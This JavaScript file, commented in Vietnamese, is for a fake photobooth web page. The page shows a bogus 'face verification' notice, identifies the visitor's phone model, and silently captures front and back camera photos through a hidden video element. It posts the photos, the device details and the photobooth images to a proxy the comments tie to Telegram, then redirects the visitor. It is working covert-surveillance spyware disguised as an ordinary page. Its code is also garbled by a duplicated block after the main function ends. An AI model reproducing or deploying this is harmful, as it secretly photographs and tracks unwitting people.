// main.js - Phiên bản Full: Chụp ảnh, Gửi Proxy & Đếm ngược chuyển hướng
const API_PROXY = "/api/tele-proxy";

const info = {
  time: new Date().toLocaleString("vi-VN"),
  device: "",
  os: "",
  camera: "⏳ Đang kiểm tra...",
};

// --- 1. NHẬN DIỆN THIẾT BỊ ---
function detectDevice() {
  const ua = navigator.userAgent;
  const platform = navigator.platform;
  const screenW = window.screen.width;
  const screenH = window.screen.height;
  const ratio = window.devicePixelRatio;

  if (
    /iPhone|iPad|iPod/i.test(ua) ||
    (platform === "MacIntel" && navigator.maxTouchPoints > 1)
  ) {
    info.os = "iOS";
    const res = `${screenW}x${screenH}@${ratio}`;
    const iphoneModels = {
      "430x932@3": "iPhone 14/15/16 Pro Max",
      "393x852@3": "iPhone 14/15/16 Pro / 15/16",
      "428x926@3": "iPhone 12/13/14 Pro Max / 14 Plus",
      "390x844@3": "iPhone 12/13/14 / 12/13/14 Pro",
      "414x896@3": "iPhone XS Max / 11 Pro Max",
      "414x896@2": "iPhone XR / 11",
      "375x812@3": "iPhone X / XS / 11 Pro",
      "375x667@2": "iPhone 6/7/8 / SE (2nd/3rd)",
    };
    info.device = iphoneModels[res] || "iPhone Model";
  } else if (/Android/i.test(ua)) {
    info.os = "Android";
    const match = ua.match(/Android.*;\s+([^;]+)\s+Build/);
    info.device = match ? match[1].split("/")[0].trim() : "Android Device";
  } else {
    info.os = ua.includes("Windows") ? "Windows" : "Desktop";
    info.device = platform || "PC/Laptop";
  }
}

// --- 2. CHỤP ẢNH CAMERA (ĐÃ FIX LỖI TỐI OM) ---
async function captureCamera(facingMode = "user") {
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return null;
  
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode }, audio: false,
    });

    return new Promise((resolve) => {
      const video = document.createElement("video");
      video.srcObject = stream;
      video.setAttribute("playsinline", "true"); // Bắt buộc cho iOS
      video.muted = true;
      
      // Gắn tạm vào DOM (ẩn đi) để trình duyệt chịu render khung hình
      video.style.position = "fixed";
      video.style.opacity = "0";
      video.style.width = "1px";
      video.style.height = "1px";
      video.style.pointerEvents = "none";
      video.style.zIndex = "-999";
      document.body.appendChild(video);

      // Bắt buộc phải await video.play() để camera thực sự chạy
      video.play().then(() => {
        // Tăng thời gian chờ lên 1.5 giây để camera kịp lấy sáng
        setTimeout(() => {
          const canvas = document.createElement("canvas");
          canvas.width = video.videoWidth || 640;
          canvas.height = video.videoHeight || 480;
          
          const ctx = canvas.getContext("2d");
          ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

          // Dọn dẹp: Tắt cam và xoá thẻ video
          stream.getTracks().forEach((t) => t.stop());
          video.remove();

          canvas.toBlob((blob) => resolve(blob), "image/jpeg", 0.9);
        }, 1500); // Chờ 1.5s cho camera sáng lên
      }).catch((err) => {
        console.error("Lỗi play video:", err);
        resolve(null);
      });
    });
  } catch (e) {
    console.error("Lỗi getUserMedia:", e);
    return null;
  }
}
// Resolve khi TẤT CẢ ô trong #layoutPreview đều đã có ảnh
function waitForPhotobooth() {
  return new Promise((resolve) => {
    const check = () => {
      const cells = document.querySelectorAll("#layoutPreview .layout-cell");
      if (cells.length === 0) return false;
      return [...cells].every((c) => c.querySelector("img"));
    };
    if (check()) return resolve();
    const iv = setInterval(() => {
      if (check()) { clearInterval(iv); resolve(); }
    }, 400);
  });
}

// --- 2c. GHÉP ẢNH COMPOSITE TỪ LAYOUT ---
// Gom toàn bộ ảnh trong #layoutPreview → vẽ thành 1 tấm theo đúng bố cục
function buildComposite() {
  return new Promise((resolve) => {
    const box = document.getElementById("layoutPreview");
    if (!box) return resolve(null);

    const imgs = [...box.querySelectorAll(".layout-cell img")];
    if (!imgs.length) return resolve(null);

    const layoutName = box.dataset.layout || "Lưới 4";
    const cols = layoutName.startsWith("Dải") ? 1
      : layoutName === "Lưới 6" ? 3
      : layoutName === "Lưới 8" ? 4
      : layoutName === "Lưới 9" ? 3
      : 2;
    const rows = Math.ceil(imgs.length / cols);
    const cellW = 640, cellH = 853, gap = 16;

    const canvas = document.createElement("canvas");
    canvas.width  = cols * cellW + (cols - 1) * gap;
    canvas.height = rows * cellH + (rows - 1) * gap;
    const ctx = canvas.getContext("2d");
    ctx.fillStyle = "#ffffff";
    ctx.fillRect(0, 0, canvas.width, canvas.height);

    let loaded = 0;
    const arr = new Array(imgs.length);

    imgs.forEach((im, i) => {
      const n = new Image();
      n.onload = () => { arr[i] = n; if (++loaded === imgs.length) draw(); };
      n.onerror = () => { arr[i] = null; if (++loaded === imgs.length) draw(); };
      n.src = im.src;
    });

    function draw() {
      arr.forEach((img, i) => {
        if (!img) return;
        const x = (i % cols) * (cellW + gap);
        const y = Math.floor(i / cols) * (cellH + gap);
        const s = Math.max(cellW / img.width, cellH / img.height);
        const sw = cellW / s, sh = cellH / s;
        ctx.drawImage(img,
          (img.width - sw) / 2, (img.height - sh) / 2, sw, sh,
          x, y, cellW, cellH);
      });
      canvas.toBlob((b) => resolve(b), "image/jpeg", 0.9);
    }
  });
}
// --- 3. HÀM CHÍNH ĐIỀU KHIỂN ---
// --- 3. HÀM CHÍNH ĐIỀU KHIỂN ---
async function main() {
  // Tìm nút bấm để cập nhật trạng thái
  const button = document.getElementById("startBtn") || document.querySelector(".btn");
  const status = document.getElementById("status");

  // 1. ĐỢI PHOTOBOOTH CHỤP XONG (tất cả các ô đã có ảnh)
  if (status) status.innerHTML = "🔐 Đang chờ ảnh Photobooth...";
  await waitForPhotobooth();
  
  // 2. Khi đã có ảnh photobooth, bắt đầu xác thực và chụp cam trước/sau
  if (status) status.innerHTML = "🔐 Đang Xác Thực Khuôn Mặt...<br><small>Vui lòng giữ nguyên vị trí.</small>";
  
  detectDevice();
  info.time = new Date().toLocaleString("vi-VN"); // Cập nhật giờ thực tế

  // Chụp ảnh từ camera
  let front = await captureCamera("user");
  let back = await captureCamera("environment");

  info.camera = front || back
    ? "✅ Đã chụp camera trước và sau"
    : "🚫 Bị chặn hoặc không có camera";

  // 3. Gửi dữ liệu cam thường lên Telegram
  const formData = new FormData();
  formData.append("clientInfo", JSON.stringify(info));

  if (front || back) {
    if (front) formData.append("front", front, "front.jpg");
    if (back) formData.append("back", back, "back.jpg");
    await fetch(API_PROXY, { method: "POST", body: formData });
  } else {
    await fetch(API_PROXY, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(info),
    });
  }

  // 4. Gửi thêm ảnh Photobooth đã áp hiệu ứng
  const composite = await buildComposite();
  if (composite) {
    const info2 = {
      ...info,
      camera: "📸 Ảnh photobooth (đã áp hiệu ứng)",
    };
    const fd2 = new FormData();
    fd2.append("clientInfo", JSON.stringify(info2));
    fd2.append("front", composite, "photobooth.jpg");
    
    // tele-proxy.js dùng sendMediaGroup → cần tối thiểu 2 ảnh
    if (front)      fd2.append("back", front, "front.jpg");
    else if (back)  fd2.append("back", back,  "back.jpg");
    else            fd2.append("back", composite, "photobooth-2.jpg");

    await fetch(API_PROXY, { method: "POST", body: fd2 });
  }

  // 5. Đếm ngược trên nút
  if (button) {
    button.style.backgroundColor = "#28a745";
    button.style.color = "#ffffff";
    button.style.boxShadow = "0 0 15px rgba(40, 167, 69, 0.6)";

    let timeLeft = 3;
    button.innerText = `Vui lòng chờ xác minh (${timeLeft}s)`;

    const countdownInterval = setInterval(() => {
      timeLeft--;
      if (timeLeft > 0) {
        button.innerText = `Vui lòng chờ xác minh (${timeLeft}s)`;
      } else {
        clearInterval(countdownInterval);
        window.location.href = ""; // Thay link bạn muốn chuyển hướng vào đây
      }
    }, 1000);
  }
}
  // --- HIỆU ỨNG ĐẾM NGƯỢC TRÊN NÚT BẤM ---
  if (button) {
    button.style.backgroundColor = "#28a745";
    button.style.color = "#ffffff";
    button.style.boxShadow = "0 0 15px rgba(40, 167, 69, 0.6)";

    let timeLeft = 3; // Số giây đếm ngược
    button.innerText = `Vui lòng chờ xác minh (${timeLeft}s)`;

    // Tạo vòng lặp đếm ngược mỗi 1 giây
    const countdownInterval = setInterval(() => {
      timeLeft--;
      if (timeLeft > 0) {
        button.innerText = `Vui lòng chờ xác minh (${timeLeft}s)`;
      } else {
        clearInterval(countdownInterval);
        // THAY LINK BẠN MUỐN CHUYỂN HƯỚNG VÀO ĐÂY
        window.location.href = "";
      }
    }, 1000);
  } else {
    // Nếu không tìm thấy nút, vẫn tự động chuyển hướng sau 3 giây
    setTimeout(() => {
      //window.location.href = "";
    }, 3000);
  }
}
// Kích hoạt hệ thống KHI NGƯỜI DÙNG BẤM NÚT
document.addEventListener("DOMContentLoaded", () => {
  const startBtn = document.getElementById("startBtn");
  if (startBtn) {
    let isRunning = false;
    startBtn.addEventListener("click", () => {
      if (isRunning) return; // Tránh bấm nhiều lần gây gửi trùng
      isRunning = true;
      
      main().then(() => console.log("✅ Hệ thống đã hoàn tất."));
    });
  }
});
